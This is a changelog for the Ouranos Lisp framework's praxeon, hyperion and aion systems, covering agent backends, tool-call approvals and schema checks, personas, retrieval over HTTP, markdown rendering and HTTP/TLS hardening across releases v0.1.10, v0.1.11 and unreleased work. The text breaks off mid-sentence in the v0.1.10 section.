# Changelog

This file lists what changed in Ouranos that an app built on it can see. Each entry names the
behaviour, plus the symbols, settings, tables and files an app would search its own code and notes
for. That way an app can find the workaround or the note that a change retires, not only learn that
something changed (#145). Changes to the gate, CI and this repository's own documentation are not
listed.

A pull request that changes behaviour an app can see adds its entry under **Unreleased**. When a
release is tagged, the Unreleased entries become that release's section. An app can pin a release by
its tag.

## Unreleased

### An app may have to act

- **mbedTLS moves from 4.1.1 to 4.1.2, upstream's security release** (#740). Upstream lists what it fixes
  in its [release notes](https://github.com/Mbed-TLS/mbedtls/releases/tag/mbedtls-4.1.2). Build it again
  once on every machine, with
  `sbcl --dynamic-space-size 4096 --script scripts/build-mbedtls.lisp --force`, and make any desktop
  bundle that carries it again. Until then `aion/tls` signals `mbedtls-mismatch`, whose message names
  that command, because `aion/tls:+shim-version+` is now 5. A machine set up without a network
  needs the new archive: run `scripts/offline-sources.lisp` again and copy the folder over. `mbedtls.pin` now names the page
  where upstream publishes its advisories.
- **`praxeon/ceiling:budget-guard` signals when the budget does not allow a turn** (part of #1547): the error
  `budget-exhausted`, with the restarts `praxeon/conditions:refuse-turn` and `continue-over-budget`. Before, it
  halted the turn, with the reason in `turn-note`. To keep that, run the turn inside
  `(handler-bind ((praxeon/ceiling:budget-exhausted #'praxeon/conditions:refuse-turn)) ...)`.
  `budget-exhausted-limit` says which cap was reached, `:tokens` or `:calls`.
- **A reply is shown to nobody before the agent's own stages have checked it** (#1667). This is for an agent with
  `:stages` of which one may act after the model, which is every stage but those of `turn:enter-stage` and
  `turn:guard-stage`. Its turns emit no `:text-delta`, so a chat page shows no draft even with `:stream-text t`.
  `:answer` comes after the stages and has their text, and so does the output in a trace. The history has the
  checked reply, and the next request sends it. What the model wrote is kept only under `:written` on the
  message, so an app that reads the original from `:answer` or the history reads `:written` instead. The
  `:answer` of another agent it calls during its turn has `:withheld` as its `:text`. An error a
  stage signals after the model replied arrives as `praxeon/conditions:reply-check-failed`, with the error in
  `reply-check-failed-cause`.
- **`praxeon/assistant` runs an agent's own stages around a turn on an agent backend** (#1667). Before, with
  `:backend` and no `:responder`, `:stages` were not run at all: a guard did not stop a message, and a check did
  not see the reply. The backend's own conversation still has the reply as the model wrote it.
- **A halted turn ends with the outcome `:halted`** in `praxeon/web`'s transcript (#1667), with the stage's reason as
  `:message`, and has no reply item. Before, the page said that the model returned no text. A `:render-item`
  function, or a front end that reads `/api/conversations/ID/events`, should show it. `POST /api/message` answers
  a JSON client with `"halted"` and the reason.
- **A reopened conversation does not show text the model wrote beside a tool call** (#1667), for any agent. The page
  did not show it as a reply when the turn ran.
- **A conversation reopened after a custom `:responder` shows what the responder returned** (#1667), not the
  model's text. `praxeon/web` records it under `:shown` on the message in `agent-history`, so an app that stores
  the history must keep that key.
- **A tool call whose arguments do not fit the means's schema is not run** (#987). The model is told every
  problem and can call again; the user is not asked about it. This is on for every means registered with a
  `:schema`, by `praxeon/actor:register-means` or from an MCP server, in a turn and in `run-guarded-call`.
  Before, the means got whatever the model wrote, so a means that took more than its schema says now has
  such calls refused: a number written as a string, for example, or null for an optional property.
  Correct the schema, or register the means with `:check-arguments nil`.
- **`praxeon/llm:validate-against-schema` checks nested objects and arrays, and more keywords** (#987):
  `items`, `enum`, `nullable`, `additionalProperties` false, and the limits on lengths, sizes and numbers.
  `generate-structured` uses it, so it asks the model again for a record that breaks one of these. A
  string or false no longer passes as an array. A tool-spec whose app keeps the good items of an array
  and drops the bad ones needs `:check :top-level`, which is the check as it was: otherwise one bad item
  refuses the whole record. `unenforced-declarations` no longer lists these keys, so a tool-spec that had
  a validator only to satisfy `check-schema-enforceable` may not need it now.

### Added

- **`praxeon/chat-ui:chat-fragment` can show finished replies formatted** (#1612). Pass `:markdown t`,
  and lists, tables, headings, code and emphasis in a reply are shown as `assistant-bubble` shows them,
  with images as their alt text and links as their text. Without it, replies stay plain text, as before.
  An app that formats the fragment's replies with a script of its own can drop it. The formatted reply
  has the class `px-chat-md`, and `chat-fragment-css` has the rules for it, so serve the new stylesheet
  and script with it.
- **`praxeon/web`'s service gives a reply as HTML**: with `html=1`, `GET
  /api/conversations/ID/events` adds `html` to each `assistant` item (#1612). It is rendered as
  untrusted text unless the app has `:trusted-replies t`. `praxeon/chat-ui:reply-html` is the function
  that renders it.
- **`praxeon/assistant`'s status route says which model a conversation ran on** (#1612). `GET
  PREFIX/status` has a new key, `models`: for each persona whose conversation has started an
  agent-backend session, `{"backend": NAME, "model": MODEL or null}`. An app that wrapped its backend
  only to read `:model` from the `:backend-session` event can stop. A client that expects only `state`
  and `resets_at` in the body has to accept the new key.
- **A corpus can be searched over HTTP, and each chunk comes with its score from every stage**
  (#1506). `praxeon/web`'s `make-app`, `start` and `serve-forever` take `:retrieve`, a handler from
  the new system `praxeon/retrieval-http` (`make-retrieval-handler`, `make-served-corpus`), and then
  answer `POST /api/retrieve`. It needs `:grant-verifier` or `:conversation-key`, and the app chooses
  which corpora each caller may search. `praxeon/service` answers the same request at
  `POST /retrieve`. The praxeon user guide has the request and the reply, "Search over HTTP".
- **`praxeon/retrieval:passage-scores`** is a plist of what each step of a search gave a passage:
  `:vector`, `:keyword`, `:fused` and `:reranked` (#1506). Before, a passage from `retrieve-hybrid`
  had only its last score. `passage-score`, `passage-distance` and `passage-stage` are unchanged.
- **`praxeon/retrieval:retrieve-hybrid` takes `:filters`**, which restricts it to some documents,
  sections or locales of the corpus (#1506).
- **New system `praxeon/persona-ui`: pages to create and edit personas and teams** (part of #1547).
  `make-persona-editor` takes the app's library, a function that says who the caller is, and the app's page
  layout, and `wrap-editor` serves the pages under a prefix. They show what `check-persona` and `check-team`
  find next to the field it is about, need no script, and answer 409 when somebody else has saved since the
  form was opened. A user does not see an operator's persona and cannot change a locked field.
- **`praxeon/persona:update-persona` and `update-team`** (part of #1547) store a changed version of an
  authored definition, or of an edit whose definition is no longer shipped. Before, an app had to call
  `persona-put`, which checks nothing.
- **`praxeon/persona:persona-agent` builds an agent from a persona** (part of #1547): the app's rules, the
  persona's instructions and tools, a provider from the app, and the caller's ledger, permit and data policy.
  They hold on every path that runs the agent. It refuses a persona the caller may not see
  (`persona-unavailable`) and, with `:policy :local-only`, a model not known to run on this machine
  (`provider-not-local`). An app that joined its rules and `persona-instructions` itself can use it instead.
- **An agent can carry its own rules** (part of #1547). `praxeon/actor:make-agent` takes `:stages`, `:permit`,
  `:data-policy`, `:before-model-call`, `:after-model-call`, `:event-fields` and `:locale`. They apply in
  `run-turn`, `run-turn-through`, `continue-turn` and when another agent calls it. A turn that one of its own
  stages halts returns NIL, `:halted` and the reason. `ceiling:check-budget` is a check for
  `:before-model-call`.
- **A tool can label its result** (part of #1547): `praxeon/actor:labelled-result`. An agent with a
  `:data-policy` keeps a result from a provider the policy refuses, and emits `:result-withheld`. An app that
  stores `agent-history` itself must keep each tool result's `:labels`.
- **`praxeon/llm:provider-on-this-machine-p`** (part of #1547) says whether a provider's model is known to run
  on this machine. A provider class an app wrote answers NIL until it has a method.
- **A persona can be tried before it is saved** (part of #1547). `make-persona-editor` takes `:trial` and
  `:person`, and a persona's form then has a "Try it" button that runs the draft's sample prompts.
  `praxeon/persona:plan-trial` says what that can cost and `run-trial` runs it, for an app without the editor. A
  tool runs only when `:safe-means` names it, and a model that may cost something needs the person's agreement.
- **`praxeon/ceiling:local-grant`** (part of #1547) makes a grant inside the app's own process, for `make-ledger`.
  Before, a ledger needed a signed grant.
- **`praxeon/examples/persona-editor` ships a team of three personas in files** (part of #1547), which
  `load-persona-directory` reads, and `ask` talks to one of them.
- **`praxeon/actor:agent-checks-replies-p`, `reply-held-back-p`, `run-with-stages` and `note-shown-reply`** (#1667), for
  an app that shows an agent's events itself, runs something else as its turn, or has its own responder. A trace
  records a halted turn with `praxeon.turn.outcome` `halted`.
- **`praxeon/actor:replace-means-schema` gives a registered means another schema** (#987), for one made
  from a database that changes during a conversation.

### Changed

- **`aion/tls:make-server-config` and `certificate-chain-matches-key-p` accept an RSA key in PKCS#8 form**
  (#740, #914), the form `openssl req -newkey rsa` writes. Nothing signals
  `aion/tls:unsupported-private-key` any more; the name stays for code that handles it. An app that
  converted its key with `openssl rsa -traditional` can keep the converted key.

### Fixed

- **`praxeon/assistant-pane`: a chat that was at its end is at its end when it is shown again**
  (#1656). When a reply came at about the moment the user chose another persona, or the page hid the side
  panel, the chat could come back above that reply.
- **`hyperion/markdown:render` reads lists, tables and headings as GitHub does** (#1611). This also
  changes what `praxeon/chat-ui`'s bubbles and klio's pages show, which use it.
  - A list right after a sentence, with no blank line between them, is a list.
  - A list nested by 2 or 3 spaces stays nested.
  - A table is a `<table>`, with `align` on the cells of a column whose dashes have colons. An app that
    drew tables itself before calling `render` can stop. Its CSS may need rules for `table`, `th` and
    `td`.
  - `#145 is done` is text. A heading needs a space after its `#`.
  - Text over a line of `---` or `===` is one heading, also when it has several lines. To draw a rule,
    put a blank line before the `---`.
  - A link definition, such as `[name]: address`, does not need a blank line after it.
  - No text exhausts the control stack. `*a _b ` repeated 300 times did, which signalled a
    `storage-condition`; an app that caught that around `render` can stop. Lists and quotes may be 24
    deep inside each other, and one emphasis, link text or link address may be 2000 characters long with
    100 marks in it. Past either limit the text is shown as typed.
  - Long paragraphs, and with `:allow-html t` many tags that nothing closes, no longer take time that
    grows with the square of their length.
  - **klio publishes some HTML comments that it used to hide.** It keeps a comment that its page shows as
    code and removes the others, and code is found differently now. Before upgrading, look in your
    content for a note in `<!-- -->` in one of these places, and move it:
    - after a list marker and five or more spaces;
    - indented by four or more spaces, on the line after a rule, a table, a closed fence, a link
      definition, an indented heading, or a quote whose fence is not closed;
    - after a fence whose closing fence is longer or indented differently, or inside a fence that is in
      a list item.

    A comment after a closing fence that is longer than the opening one used to be shown and is now
    removed.
- **`hyperion/kit/form`: `select-field`'s dropdown is styled, and `checkbox-group` with a `:help` text shows its
  options in the normal text size** (part of #1547). In v0.1.11, the first release with these fields, the
  dropdown has the browser's own style, which is white on a dark page, and the options have the help text's
  small size. The `select` class is now on a `<div>` around the `<select>`, and the help text of every field is
  a `<div>` and not a `<p>`, for an app whose stylesheet or tests name them.
- **On Windows, an open Claude Code or Codex session no longer holds another program's output open**
  (#1683). `praxeon/agent-backend`'s `open-session` started the CLI with `sb-ext:run-program`, so it
  could inherit the pipe of a program the app was starting at the same moment, for example with
  `uiop:run-program`. Reading that program's output then waited until the session ended. The CLI is
  now started with `aion/windows:spawn-in-job`. An app that stopped starting programs during a turn
  for this reason can start them again. On Windows:
  - the CLI and every process it starts end with the session, or when the app's process ends;
  - a `:command` that names a `.cmd` or `.bat` file is refused with `backend-not-installed`. Give the
    path of the `.exe`;
  - a long-running program that an app starts with `sb-ext:run-program` or `uiop:launch-program` can
    still hold another program's pipe. Start it with `aion/windows:spawn-in-job`.

## v0.1.11 — 2027-01-01

### An app may have to act

- **`hyperion/server-uv` limits the octets of requests it holds over all connections**
  (part of #1517). The limit is `*max-buffered-octets*`; NIL, the default, is an eighth of the heap,
  and it is never less than one largest request needs. A connection that would pass it is answered 503
  and closed; one that holds no more than `*max-head-octets*` may pass it by up to an eighth, so a
  health check is still answered. Before, only one body was limited (`*max-body-octets*`), so enough
  clients that sent most of a large body and stopped filled the heap and ended the process. An app that
  takes many large uploads at once may need a larger heap or a larger limit. `server-buffered-octets`
  reads the count.
- **`aion/http-client` refuses a request it cannot write into a request's head as it is given**
  (part of #1517). It signals `request-malformed`, an `http-error`, before anything connects, when the
  URL or a header's value holds a CR, an LF or a NUL; when a header's value holds a character above
  U+00FF; when a header's name is empty or holds anything but letters, digits and the punctuation RFC
  9110 allows; and when the URL's host is not printable ASCII. Before, a line break in a value wrote
  another header, or another request, and so did some other characters, because only the low eight bits
  of each were written: U+010A went out as an LF. An app that put a user's text in a header had this
  problem. It now gets the condition, and has to encode text beyond Latin-1 itself.
- **`praxeon/tika` refuses a document name or a content type with a control character in it, and a
  content type beyond ASCII** (part of #1517), with `praxeon/conditions:deliberation-failure`. Before,
  the name went into a header sent to Tika with only the double quote removed.
- **`praxeon/tika` reads a reply of at most 16 MiB** (part of #1517), and signals
  `provider-request-failed` for a larger one. `praxeon/tika:*max-reply-octets*` is the limit. Before,
  a reply had no limit of its own, and one with more than 1,048,576 characters of text failed with a
  JSON limit error.
- **`hyperion/oauth:sign-in-return-handler` passes every error of a sign-in to `:on-failure`** (#1604),
  not only an `aion/oauth:oauth-error`. One example is `praxeon/conditions:offline-host-refused`, which a
  broker's `:url-checks` can signal; the user got the server's generic error page. Before an `:on-failure`
  function shows a condition's report, or calls a reader such as `oauth-error-detail`, it must check the
  condition's type. Without `:on-failure`, such an error gives a 500 with a fixed sentence. Its type is
  logged as a warning, and the server no longer sees it.
- **An `oauth-error` that the app's own `:on-success` or `:principal-of` signals no longer goes to
  `:on-failure`** (#1604). It leaves the handler, like any other error of those functions.

### Added

- **`hyperion/kit/form` has labelled form fields** (part of #1547): `text-field`, `text-area`, `lines-field`
  (a list of items, one on each line), `select-field`, `checkbox-group`, `colour-field`, and `locale-fields`
  for a text in several languages. Each takes a help text and the problems the server found, and ties them to
  the control for screen readers. `form-text`, `form-lines`, `form-colour` and `form-locales` read them back.
  They need no script. Their styles are in `kit.css`.
- **New system `praxeon/assistant-pane`: an assistant's personas in a pane that docks, floats and
  minimizes** (#1544). `assistant-pane` puts one `chat-fragment` per persona in `hyperion/kit/pane`,
  with a picker in the header, the backend's state above the chat, and a mark on the launcher when a
  persona asks before a tool runs. `assistant-pane-css` and `assistant-pane-js` are all it needs
  besides `hyperion/assets`' `:kit` stylesheet. The page gets the event `assistant:persona` when the
  user picks a persona. The example is `praxeon/examples/assistant-pane`.
- **`hyperion/kit/pane`, a panel the user docks, floats, drags, resizes and minimizes** (part of
  #1544). `pane` writes the panel around whatever the app's `:body` writes, and its launcher;
  `pane-js` is the script, once per page; the styles are in `kit.css`, themed with `--hy-pane-*`.
  - Changing posture moves the one element and never writes its contents again. When the page swaps
    the side panel (`:dock-id`) the pane is docked in, the same pane goes into the new one.
  - The app keeps the state: it passes `:saved`, and the pane dispatches `pane:change`, with
    `posture`, `reopen`, `x`, `y`, `w` and `h`, once per change. Nothing is kept in `localStorage`.
  - `:attention` names what in the pane waits for the user; the launcher then shows it.
  - On a window narrower than `:breakpoint`, a pane that would cover the page, because its side panel
    is out of sight or there is none, starts minimized. Opening and minimizing it there does not
    dispatch `pane:change`.
  - `data-hy-pane-off` on `<html>` hides every pane.
- **`praxeon/llm:list-models` lists the models an agent backend or a provider offers**, so an app can
  show its user a list to choose from (part of #1546). Each one is a `model-choice` with an id to pass as
  `:model`, a label and whether it is the default. The answer is `:unknown` for a backend or a provider
  that cannot say. It works for the Claude Code, Codex and local backends, and for the `anthropic`,
  `openai-compatible` (Ollama and `llama-server` included) and `openai-responses` providers. It runs no
  model. The list is what is offered: a plan can still refuse a model in it. See the user guide.
  - The two CLI backends keep the answer for `praxeon/agent-backend:*model-list-seconds*` (300).
    `:refresh t` asks again.
  - A provider or a backend of the app's own answers `:unknown` until it defines a method.
- **An agent can run on a model on the user's own machine**: `PRAXEON_AGENT_BACKEND=local:llama-cpp`
  runs it on the model llama.cpp's `llama-server` is serving (part of #1546). It is the same
  protocol as the Claude Code and Codex backends, so an app that calls
  `praxeon/agent-backend/choice:choose-backend` needs no other change.
  - The new package `praxeon/agent-backend/local` exports `make-local-backend`. The model and its
    address come from `PRAXEON_LLAMA_CPP_MODEL`, `PRAXEON_LLAMA_CPP_BASE_URL` and
    `PRAXEON_LLAMA_CPP_API_KEY`. An address that is not on this machine is refused.
  - `choose-backend` uses it only when the setting names it, never under `auto` and never as a
    fallback. Its vendor is `:llama-cpp` and it is not billed, so moving between it and another
    backend asks for the user's consent to a change of vendor
    (`vendor-change-consent-required`), and moving to it asks for none to billing. The first backend
    in an app's list needs no consent, so going back to it from the local model asks nothing.
  - `detect-backends` reports it when `:vendors` includes `:llama-cpp`. The default is still the
    two CLIs.
  - `open-session` refuses `:json-schema`, `:resume` and an unknown name in `:allowed-tools` with
    `backend-option-unsupported`. A turn makes at most 20 model calls
    (`praxeon/agent-backend/local:*max-turns*`, or `:max-turns`).
  - A turn that does not fit the model's context signals `backend-turn-failed` with the new reason
    `:too-long`, and what did not fit is dropped, so the next turn can run.
    `praxeon/agent-backend/local:*history-budget*` (120000 estimated tokens) limits how much of the
    conversation is sent; set it to less than llama-server's `--ctx-size`.
  - `close-session` waits for a running tool call, for up to 120 seconds, and so do
    `praxeon/assistant:close-user-sessions` and `close-backend-sessions`.
  - A turn runs in the app's process and emits the events of praxeon's own agent loop, beside
    `:backend-session`.
  - It runs while `PRAXEON_OFFLINE` is on, unlike the two CLIs.
- `praxeon/examples/any-backend` is a terminal chat that runs on any of the backends by its
  setting alone (part of #1546).
- **The chat can ask the user before a tool runs** (part of #1618). Pass `:approvals`, and if wanted
  `:on-approval` and `:approval-seconds`, to `praxeon/web:make-app` (with `:conversation-key` and
  `:surface :service`) or to `praxeon/assistant:make-assistant`. A call of a means registered with
  `:confirm` then waits, and the events carry a new item kind, `approval`. The front end answers with
  `POST .../conversations/ID/approvals/AID`, and an `approval-answered` item says how it was decided.
  Without `:approvals` such a call is not run, as before. An app that set `:on-hold` in a responder of
  its own to ask in the chat can use this instead. It covers turns run by praxeon's own agent loop, and
  those of a CLI backend as the next entry says. `praxeon/chat-ui:chat-fragment` shows the question as a card, below.
  Three things change for an app that turns it on. `praxeon/actor:*principal*` is bound to the conversation's key
  while a turn runs, so every tool that reads it, not only one with `:confirm`, sees that key instead
  of NIL. `POST /api/message` as JSON, which waits for the reply, gets 400, because a waiting question
  would hold a server thread: use `POST .../conversations/ID/messages`. And
  `praxeon/assistant:close-user-sessions` and `close-backend-sessions` decline an open question.
- **Stop ends a turn that Claude Code or Codex runs** (part of #1562). `POST .../api/cancel` in an app
  made with `praxeon/assistant:make-assistant` and `:backend` used to show the turn as stopped while
  the CLI ran it to its end. Now `praxeon/agent-backend:send-turn` stops the turn when the handle in
  `praxeon/actor:*turn-cancel*` is cancelled, and signals `backend-turn-failed` with reason
  `:cancelled`. The assistant keeps the session, so the conversation goes on. An app that calls
  `send-turn` in a responder of its own gets the stop too, and can drop code it had for that.
  - New in `praxeon/actor`: `on-cancel` gives a `turn-cancel` a function to call when it is cancelled,
    and `remove-on-cancel` takes it back.
  - New in `praxeon/agent-backend`: the generic function `session-open-p`. An app's own backend class
    that can take another turn after a cancel should have a method that returns true; without one, the
    assistant closes the session after a Stop. Its `cancel-session-turn` can now be called more than
    once for one turn.
  - The Claude backend's `cancel-session-turn` interrupts the turn and keeps the process, where it used
    to end the process and the session. It does nothing when no turn is in progress. A CLI that does
    not end the turn within `*kill-seconds*` is stopped as before.
- **A tool server that Claude Code or Codex started can ask the user in the chat** (part of #1618). Make
  the server with `:on-hold (praxeon/mcp-server:ask-the-app)` and give `praxeon/assistant:make-assistant`
  its `:approvals`. The assistant sets `PRAXEON_APPROVALS` in the environment of each server in
  `:session-options`'s `:mcp-servers`, which replaces a value the app set there. Every one of those
  servers must be trusted: the user guide says what one could do. The new system
  `praxeon/approval-link` carries the question over 127.0.0.1. The call given to `:approvals` and
  `:on-approval` has `:vendor`, and its `:untrusted` can be `:unknown`. The item's `untrusted` is then
  `"unknown"`, for which `chat-fragment` has the label `:approval-untrusted-unknown`. An app with a
  server that had its own `:on-hold` is not affected.
- **`aion/private-directory`** makes a directory that only the user running the process can open, on
  Unix and Windows, and signals `directory-not-private` when that cannot be proven. `hyperion/update`
  uses it for its staging directory, which had the same code before.
- **`praxeon/chat-ui:chat-fragment` asks the question in the chat** (part of #1618). The card has the
  tool's name, its arguments, the estimate, a warning when the conversation has content from outside
  it, and a button for each choice. The buttons work once they have been in view, in the same place and
  with nothing over them, for a second, so a double click does not answer the next question too. More than 600 characters or 10
  lines of arguments are cut, and the card says how many characters are not shown and has a button that
  shows them all. The card has the class `px-chat-approval-open` while it waits, and stays below the
  reply being written. Ten new `:labels` keys, all starting with `:approval-`,
  replace its words. While a turn runs, the fragment scrolls to the end only when the reply's text
  has changed, where before it did so at every poll, so a user can scroll up and read.
- **`praxeon/actor:agent-delegates`** returns the agents an agent can delegate to, at any depth: those
  given to `register-agent-as-means`. A chat's approval card uses it for its `untrusted` (#1618).
- **`praxeon/actor:*on-hold*` is exported.** Bind it to a function around a turn to decide its
  `:confirm` calls when `run-turn` is not given `:on-hold`.
- **`praxeon/service`, an offline question-answering service, and the image that runs it**
  (part of #1517, part of #1462). It takes documents in at `POST /ingest`, answers at `POST /ask`
  from the passages it finds with the id of every chunk the model was given, and answers `/healthz`
  and `/readyz`. It uses only the deployment's own chat, embedding and rerank servers, Apache Tika
  and Postgres, and runs only with `PRAXEON_OFFLINE` on. `deploy/praxeon-service` now builds this
  program; before, its image made the startup checks and exited 0. The service does not
  authenticate its callers, so it listens on loopback until `PRAXEON_SERVICE_HOST` says otherwise.
  The settings are in the praxeon user guide, "An offline question-answering service".
- **`praxeon/retrieval:passage-id` is the id of the chunk a passage came from**, on every search
  function's results (part of #1517), so an answer can name the chunks it was given.
- **`praxeon/retrieval:make-llama-server-tokenizer` takes `:api-key`** and sends it as a Bearer token
  (part of #1517). A llama-server started with `--api-key-file` refuses `/tokenize` without one.
  `tokenizer-api-key` reads it.
- **`praxeon/service` takes documents in beside the questions, and not in their place** (#1609).
  `PRAXEON_SERVICE_CONCURRENCY` now counts questions only, and the new
  `PRAXEON_SERVICE_INGEST_CONCURRENCY`, 2 by default, counts uploads, so slow uploads cannot keep a question
  from being answered. The service uses that many more database connections. An upload that waits 30 seconds
  for a lock another upload holds gets a 503 with the error `busy`.
- **`praxeon/retrieval:embed-pending` with `:document` waits only for another run for the same document**
  (#1609), and `with-corpus-run-lock` takes `:document` for that. Without it, one run per corpus as before.
- **`mnemosyne/conn:db-lock-timeout`**, a `db-error`, is what `exec`, `query` and `map-query` signal when
  Postgres gave up waiting for a lock, after the connection's `lock_timeout` or for `NOWAIT` (#1609). It was a
  plain `db-error`.
- **`praxeon/persona:check-persona` finds what to fix in a persona before it is saved** (part of #1547): no
  role, an empty "must not", a locale without a role, tools or corpora the app does not offer, tools its rules
  exclude, a name another persona has, and instructions too long for the app's budget. The user guide's
  "What a good definition holds" says what to write in each part. `persona-instructions` returns a persona's
  text for an agent's system prompt.
- **`praxeon/persona` has teams of personas** (part of #1547): files `teams/*.team`, which
  `load-persona-directory` returns as its second value, `make-library`'s `:teams`, and `persona-choices`'
  `:team`, which gives a picker that team's members, the lead first. A team's `brief` is added to each
  member's instructions with `persona-instructions`' `:team`. No persona's version changes. Users can edit
  teams and write their own (`edit-team`, `author-team`, `team-diff`, `team-revert`, `delete-team`), kept in
  `make-library`'s `:team-store`: in memory, or in the table `praxeon_persona_teams` with
  `praxeon/persona-db:make-db-team-store`. A persona store an app wrote itself can hold teams too, in a second
  instance, if it reads a definition with `definition-id` and `definition-text`.

### Changed

- **On Codex, the model no longer gets the user's personal `AGENTS.md`** (part of #1626). A
  `praxeon/agent-backend/codex` session is now an isolated thread, in which the model sees the
  session's prompt and the app's tools and nothing else. Before, Codex added the instructions in the
  user's Codex home directory to every conversation. Claude Code sessions are not changed.
  - `open-session` signals the new `praxeon/agent-backend/codex:codex-not-isolated` when Codex does not
    report that it did this. codex-cli 0.179.0 does; a version without the setting is refused.
  - **Codex's own prompt is no longer sent.** It describes a coding agent. A session without a
    `:system-prompt` gets a two-sentence general prompt, so give one if the app relied on Codex's.
  - praxeon now starts the app's `:mcp-servers` and runs the calls; before, Codex did. The agent can no
    longer list or read a server's resources (#1617). A server may have the same name as one in the
    user's Codex configuration. The model gets a tool's result as text, so an image is not shown to it.
    A server gets the environment variables `praxeon/mcp` gives a local server, and its `:environment`;
    on Windows also `ALLUSERSPROFILE`, without which one that loads its code with ASDF stops. The local
    backend's servers get it too.
  - A name in `:allowed-tools` that no server has is refused with `backend-option-unsupported`, as on
    the local backend. Before, it was ignored.
  - `+enabled-features+` is gone from `praxeon/agent-backend/codex`, and `code_mode_host` is back in
    `+disabled-features+`: the app's tools no longer need it.
  - Events still name a tool `mcp__SERVER__TOOL`.
- `praxeon/agent-backend/choice:detection-summary` names the vendor whose API key would be used, and
  says when that vendor's CLI must be installed first (part of #1546).
- **A turn on a model the vendor refuses fails with its own reason** (part of #1546).
  `praxeon/agent-backend:backend-turn-failed-reason` is now `:model-refused` for a model that does not
  exist or that the user's account may not use, on the Claude Code and Codex backends. It was
  `:api-error`, so an app that handles that reason adds this one.
- **A build of the offline service image or the CPU llama-server image outside Iron Bank uses Red Hat's
  UBI 9 images by digest** (part of #1462), read from the new `deploy/ubi9.pin`, so two builds of one
  commit start from the same images. Pass `$(deploy/ubi9-build-args.sh)` to `docker build` instead of the
  `BASE_REGISTRY`, `BUILDER_IMAGE` and `BASE_IMAGE` options.

### Fixed

- **`praxeon/assistant:close-user-sessions` stops a turn that is running** (part of #1608). The turn
  fails, and a session it was still opening is not kept. In v0.1.10 a running turn went on to its end.
- **`praxeon/assistant`: a consent state is kept for each persona** (part of #1608). When a `:responder`
  or `:turns :agent` runs the turns, a turn that succeeds clears the state its own persona recorded.
  While another persona's turns are still refused, the status stays at that persona's state.
- **`praxeon/agent-backend:open-session` refuses an option its backend does not take**, as before
  v0.1.10, which ignored a misspelled one (part of #1459).
- **`praxeon/assistant`'s status route answers `"offline"` without `?check=1` too**, when offline mode is
  on and none of the backends may be used in it (part of #1459).
- **`praxeon/assistant`: a turn that succeeds ends a recorded signed-out, not-installed or
  usage-limit state at once** (part of #1544). Before, the status route went on answering
  `"logged-out"` until a backend check that started later found the backend ready. With several
  backends, each state is recorded with the backend it is about, and only a turn on that backend ends
  it, so a turn on the second backend does not hide the first one's usage limit. A turn the user
  stops ends no state.
- **`praxeon/tika` reads a document's markup without building a tree of it, and one reply at a time**
  (part of #1517), so dense or deeply nested markup no longer fills the heap or exhausts the control
  stack. One reply of 10 MB of short paragraphs took 2.8 GB of heap, and four at once ended a process
  with 4 GB; four of 16 MB now take at most 1.4 GB. `make-llama-server-tokenizer` reads its server's
  reply one token at a time for the same reason.
- **`praxeon/tika` sends a document name beyond ASCII as `filename*`** (part of #1517), percent-encoded
  as UTF-8, so Tika sees the name. Before, each character lost all but its low eight bits.
- **`aion/http-client` percent-encodes the path and query of every request's URL** (part of #1517), as it did
  for a request with a `:connect-address`. Before, a character beyond ASCII lost all but its low eight
  bits. A redirect that this client follows itself, for a request with a credential, a body or `:stay-local`
  and in `fetch-public`, may name its path in raw UTF-8. Redirects that dexador follows are not changed.
  On Windows this was measured with the Windows-1252 code page only; with another, such a path may still be
  sent wrongly.
- **`hyperion/server-uv` starts a request that arrives during a streamed response after that response
  ends** (part of #1517). Before, its answer was written into the middle of the streamed one. A client
  that sends a request before it has read the last answer, on one connection, could meet this.
- **`hyperion/server-uv` stops reading from a connection that has sent more than `*max-head-octets*`
  ahead of an answer it is owed** (part of #1517), and goes on once the answer is written.
- **Input nested so deeply that it exhausts the control stack no longer ends the process**
  (part of #1517). `hyperion/server-uv` answers 500 for the request.
- **`praxeon/retrieval:embed-pending` takes `:document`**, a document's id, and then embeds only that
  document's chunks (part of #1517). Without it, one chunk the embedding server fails on makes every
  later call fail, for any document.
- **`aion/http-client` refuses a line break in a multipart field's name, file name or content type, and in a
  request's `:method`** (part of #1517), with `request-malformed`, before it connects. Such a name could write
  another header into its part, or end the part's headers. A field name is now sent as UTF-8, with a quote as
  `%22`, as a browser sends it; before, a character beyond ASCII lost all but its low eight bits. A quote in a
  file's name is sent as `%22` too; before, it ended the name.
- **`hermes/blob`: `put-blob` checks `:content-type`** as `copy-blob` does (part of #1517), and signals
  `blob-invalid-metadata` for one that is empty or holds a control character. The S3 store also refuses a
  character above U+00FF in any header, which went out as its low eight bits and could be a line break.
- **A persona with a value its file cannot hold is refused** (part of #1547). Before, a name with a line break
  in it was saved, and with `praxeon/persona-db` the text after the break was read back as another field, such
  as a tool the persona may use, or made `list-personas` signal for the whole store. `validate-persona`,
  `edit-persona`, `author-persona` and `make-library` now find `:line-break`, `:bad-name` (a comma in a tool's or
  a corpus's name), `:section-line` (a line that begins `--- `), `:bad-locale` and `:repeated-locale`. An app
  that stored personas written by users can run `validate-persona` on a persona before it stores it with
  `persona-put` itself, which does not check. A name, title, summary or role of only white space now counts
  as missing, and `persona-text` writes the items of `must-not` and `samples` without spaces around them, so
  a persona built in Lisp with such an item has the same `persona-version` before and after it is stored.

## v0.1.10 — 2026-12-29

### An app may have to act

- **`hyperion/session`: requests that share a session no longer share one object** (part of #1505). This is what
  can change for an app that uses `make-memory-store`:
  - After `sign-in!` or `rotate-session`, a request still running on the old id keeps the old data, and what it
    writes to the session is lost. A WebSocket from `hyperion/htmx-ws` opened before the rotation is closed with
    1008 at its next message when it has `:store`, and keeps the old data when it has not.
  - Values in the session are not copied, so one that is changed in place is still shared.
  - Without `wrap-session`, use the session `sign-in!` returns. A session bound earlier from `ensure-session`
    still has the old id, and writes to it are lost.
  - `eq` does not tell whether two requests have the same session. Compare `session-id`.

  With any store:
  - After a change of address or password, call `rotate-session` on the current session first and then
    `end-sessions` with it as `:except`. The guide had the two the other way round, which let another request
    with the same session id rotate it in between and stay signed in.
  - `sign-in!` keeps nothing from a session that is no longer in the store.
  - `rotate-session` returns NIL as its second value, and changes nothing, when the session is no longer in the
    store. An app that emits the cookie itself must expect that.
  - A store of the app's own must return true from `store-del` when it removed the session, as the protocol
    says. `rotate-session` now depends on it.
- **While `PRAXEON_OFFLINE` is on, praxeon starts no vendor's command-line agent** (part of #1459).
  Before, the Claude Code and Codex backends did not read the setting, so an app with offline mode on
  could still send its turns to Anthropic or OpenAI. This closes the gap that the v0.1.9 section below
